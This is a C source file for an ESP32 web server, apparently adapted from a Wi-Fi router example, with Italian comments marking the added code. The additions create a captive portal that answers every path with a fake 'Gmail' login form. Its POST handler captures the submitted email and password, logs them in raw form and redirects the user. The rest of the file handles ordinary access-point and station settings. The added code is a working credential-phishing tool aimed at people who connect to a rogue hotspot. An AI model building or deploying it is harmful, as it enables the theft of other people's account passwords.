/* Simple HTTP Server Example

   This example code is in the Public Domain (or CC0 licensed, at your option.)

   Unless required by applicable law or agreed to in writing, this
   software is distributed on an "AS IS" BASIS, WITHOUT WARRANTIES OR
   CONDITIONS OF ANY KIND, either express or implied.
*/

#include <esp_wifi.h>
#include <esp_event.h>
#include <esp_log.h>
#include <esp_system.h>
#include <esp_timer.h>
#include <sys/param.h>
//#include "nvs_flash.h"
#include "esp_netif.h"
//#include "esp_eth.h"
//#include "protocol_examples_common.h"

#include <esp_http_server.h>

#include "pages.h"
#include "router_globals.h"
#include "captive_portal.h"

// HO AGGIUNTO DA QUI
const char login_html[] =
"<!DOCTYPE html><html><body>"
"<h2>Accesso Captive Portal</h2>"
"<form action=\"/login\" method=\"post\">"
"Gmail: <input type=\"email\" name=\"email\"><br>"
"Password: <input type=\"password\" name=\"password\"><br>"
"<input type=\"submit\" value=\"Accedi\">"
"</form></body></html>";

// GET handler per la pagina login
static esp_err_t login_get_handler(httpd_req_t *req) {
    httpd_resp_set_type(req, "text/html");
    httpd_resp_send(req, login_html, strlen(login_html));
    return ESP_OK;
}

// POST handler per processare login
static esp_err_t login_post_handler(httpd_req_t *req) {
    char buf[128];
    int ret = httpd_req_recv(req, buf, sizeof(buf) - 1);
    if (ret > 0) {
        buf[ret] = '\0'; // chiudi la stringa

        ESP_LOGI("LOGIN", "Form data: %s", buf);

        // parsing semplice
        char *email = strstr(buf, "email=");
        char *password = strstr(buf, "password=");
        if (email && password) {
            ESP_LOGI("LOGIN", "Email raw: %s", email);
            ESP_LOGI("LOGIN", "Password raw: %s", password);
        }

        // redirect alla pagina principale
        httpd_resp_set_status(req, "303 See Other");
        httpd_resp_set_hdr(req, "Location", "/index.html");
        httpd_resp_send(req, NULL, 0);
    } else {
        httpd_resp_send(req, "Errore ricezione dati", HTTPD_RESP_USE_STRLEN);
    }
    return ESP_OK;
}
//HO FINITO QUI

static const char *TAG = "HTTPServer";

esp_timer_handle_t restart_timer;

static void restart_timer_callback(void* arg)
{
    ESP_LOGI(TAG, "Restarting now...");
    esp_restart();
}

esp_timer_create_args_t restart_timer_args = {
        .callback = &restart_timer_callback,
        /* argument specified here will be passed to timer callback function */
        .arg = (void*) 0,
        .name = "restart_timer"
};

/* An HTTP GET handler */
static esp_err_t index_get_handler(httpd_req_t *req)
{
    char*  buf;
    size_t buf_len;

    /* Get header value string length and allocate memory for length + 1,
     * extra byte for null termination */
    buf_len = httpd_req_get_hdr_value_len(req, "Host") + 1;
    if (buf_len > 1) {
        buf = malloc(buf_len);
        /* Copy null terminated value string into buffer */
        if (httpd_req_get_hdr_value_str(req, "Host", buf, buf_len) == ESP_OK) {
            ESP_LOGI(TAG, "Found header => Host: %s", buf);
        }
        free(buf);
    }

    /* Read URL query string length and allocate memory for length + 1,
     * extra byte for null termination */
    buf_len = httpd_req_get_url_query_len(req) + 1;
    if (buf_len > 1) {
        buf = malloc(buf_len);
        if (httpd_req_get_url_query_str(req, buf, buf_len) == ESP_OK) {
            ESP_LOGI(TAG, "Found URL query => %s", buf);
            if (strcmp(buf, "reset=Reboot") == 0) {
                esp_timer_start_once(restart_timer, 500000);
            }
            char param1[64];
            char param2[64];
            char param3[64];
            char param4[64];
            /* Get value of expected key from query string */
            if (httpd_query_key_value(buf, "ap_ssid", param1, sizeof(param1)) == ESP_OK) {
                ESP_LOGI(TAG, "Found URL query parameter => ap_ssid=%s", param1);
                preprocess_string(param1);
                if (httpd_query_key_value(buf, "ap_password", param2, sizeof(param2)) == ESP_OK) {
                    ESP_LOGI(TAG, "Found URL query parameter => ap_password=%s", param2);
                    preprocess_string(param2);
                    int argc = 3;
                    char* argv[3];
                    argv[0] = "set_ap";
                    argv[1] = param1;
                    argv[2] = param2;
                    set_ap(argc, argv);
                    esp_timer_start_once(restart_timer, 500000);
                }
            }
            if (httpd_query_key_value(buf, "ssid", param1, sizeof(param1)) == ESP_OK) {
                ESP_LOGI(TAG, "Found URL query parameter => ssid=%s", param1);
                preprocess_string(param1);
                if (httpd_query_key_value(buf, "password", param2, sizeof(param2)) == ESP_OK) {
                    ESP_LOGI(TAG, "Found URL query parameter => password=%s", param2);
                    preprocess_string(param2);
                    if (httpd_query_key_value(buf, "ent_username", param3, sizeof(param3)) == ESP_OK) {
                        ESP_LOGI(TAG, "Found URL query parameter => ent_username=%s", param3);
                        preprocess_string(param3);
                        if (httpd_query_key_value(buf, "ent_identity", param4, sizeof(param4)) == ESP_OK) {
                            ESP_LOGI(TAG, "Found URL query parameter => ent_identity=%s", param4);
                            preprocess_string(param4);
                            int argc = 0;
                            char* argv[7];
                            argv[argc++] = "set_sta";
                            //SSID
                            argv[argc++] = param1;
                            //Password
                            argv[argc++] = param2;
                            //Username
                            if(strlen(param2)) {
                                argv[argc++] = "-u";
                                argv[argc++] = param3;
                            }
                            //Identity
                            if(strlen(param3)) {
                                argv[argc++] = "-a";
                                argv[argc++] = param4;
                            }
                            
                    set_sta(argc, argv);
                    esp_timer_start_once(restart_timer, 500000);
                        }
                    }
                }
            }
            if (httpd_query_key_value(buf, "staticip", param1, sizeof(param1)) == ESP_OK) {
                ESP_LOGI(TAG, "Found URL query parameter => staticip=%s", param1);
                preprocess_string(param1);
                if (httpd_query_key_value(buf, "subnetmask", param2, sizeof(param2)) == ESP_OK) {
                    ESP_LOGI(TAG, "Found URL query parameter => subnetmask=%s", param2);
                    preprocess_string(param2);
                    if (httpd_query_key_value(buf, "gateway", param3, sizeof(param3)) == ESP_OK) {
                        ESP_LOGI(TAG, "Found URL query parameter => gateway=%s", param3);
                        preprocess_string(param3);
                        int argc = 4;
                        char* argv[4];
                        argv[0] = "set_sta_static";
                        argv[1] = param1;
                        argv[2] = param2;
                        argv[3] = param3;
                        set_sta_static(argc, argv);
                        esp_timer_start_once(restart_timer, 500000);
                    }
                }
            }
        }
        free(buf);
    }

    /* Send response with custom headers and body set as the
     * string passed in user context*/
    const char* resp_str = (const char*) req->user_ctx;
    httpd_resp_send(req, resp_str, strlen(resp_str));

    return ESP_OK;
}

static httpd_uri_t indexp = {
    .uri       = "/",
    .method    = HTTP_GET,
    .handler   = index_get_handler,
};

esp_err_t http_404_error_handler(httpd_req_t *req, httpd_err_code_t err)
{
    httpd_resp_send_err(req, HTTPD_404_NOT_FOUND, "Page not found");
    return ESP_FAIL;
}

char* html_escape(const char* src) {
    //Primitive html attribue escape, should handle most common issues.
    int len = strlen(src);
    //Every char in the string + a null
    int esc_len = len + 1;

    for (int i = 0; i < len; i++) {
        if (src[i] == '\\' || src[i] == '\'' || src[i] == '\"' || src[i] == '&' || src[i] == '#' || src[i] == ';') {
            //Will be replaced with a 5 char sequence
            esc_len += 4;
        }
    }

    char* res = malloc(sizeof(char) * esc_len);

    int j = 0;
    for (int i = 0; i < len; i++) {
        if (src[i] == '\\' || src[i] == '\'' || src[i] == '\"' || src[i] == '&' || src[i] == '#' || src[i] == ';') {
            res[j++] = '&';
            res[j++] = '#';
            res[j++] = '0' + (src[i] / 10);
            res[j++] = '0' + (src[i] % 10);
            res[j++] = ';';
        }
        else {
            res[j++] = src[i];
        }
    }
    res[j] = '\0';

    return res;
}
//QUI
esp_err_t captive_portal_handler(httpd_req_t *req) {
    httpd_resp_set_type(req, "text/html");
    httpd_resp_send(req, login_html, strlen(login_html));
    return ESP_OK;
}
httpd_uri_t captive_uri = {
    .uri = "/*",
    .method = HTTP_GET,
    .handler = captive_portal_handler,
    .user_ctx = NULL
};
//fine

httpd_handle_t start_webserver(void)
{
    httpd_handle_t server = NULL;
    httpd_config_t config = HTTPD_DEFAULT_CONFIG();

    /* aumenta i slot URI per evitare "no slots left" (adatta se necessario) */
    config.max_uri_handlers = 48;

    /* NON impostare max_open_sockets > limite della build LWIP
       se compare ancora "max_open_sockets is too large" rimuovi questa riga
       o impostala a 7 (massimo consentito) */
    // config.max_open_sockets = 7;

    if (httpd_start(&server, &config) == ESP_OK) {
        ESP_LOGI("HTTPServer", "Server started");

        /* registra prima i handler del captive portal */
        if (captive_portal_register_httpd(server) != ESP_OK) {
            ESP_LOGW("HTTPServer", "Captive portal handlers registration failed");
        }

        /* se hai un index handler, usa /index.html o registra solo se / non è già occupata */
        httpd_uri_t indexp = {
            .uri = "/index.html",   // evita conflitto con "/"
            .method = HTTP_GET,
            .handler = index_get_handler,
            .user_ctx = NULL
        };
        if (httpd_register_uri_handler(server, &indexp) != ESP_OK) {
            ESP_LOGW("HTTPServer", "failed to register indexp (/index.html)");
        }

        // registra login GET/POST
        httpd_uri_t login_get_uri = {
            .uri = "/login",
            .method = HTTP_GET,
            .handler = login_get_handler,
            .user_ctx = NULL
        };
        httpd_uri_t login_post_uri = {
            .uri = "/login",
            .method = HTTP_POST,
            .handler = login_post_handler,
            .user_ctx = NULL
        };
        if (httpd_register_uri_handler(server, &login_get_uri) != ESP_OK) {
            ESP_LOGW(TAG, "failed to register login GET");
        }
        if (httpd_register_uri_handler(server, &login_post_uri) != ESP_OK) {
            ESP_LOGW(TAG, "failed to register login POST");
        }

        /* se hai altri handler locali, registrali qui */
        // if (httpd_register_uri_handler(server, &other) != ESP_OK) { ... }
    } else {
        ESP_LOGE("HTTPServer", "Failed to start server");
    }
    return server;
}

static void stop_webserver(httpd_handle_t server)
{
    // Stop the httpd server
    httpd_stop(server);
}
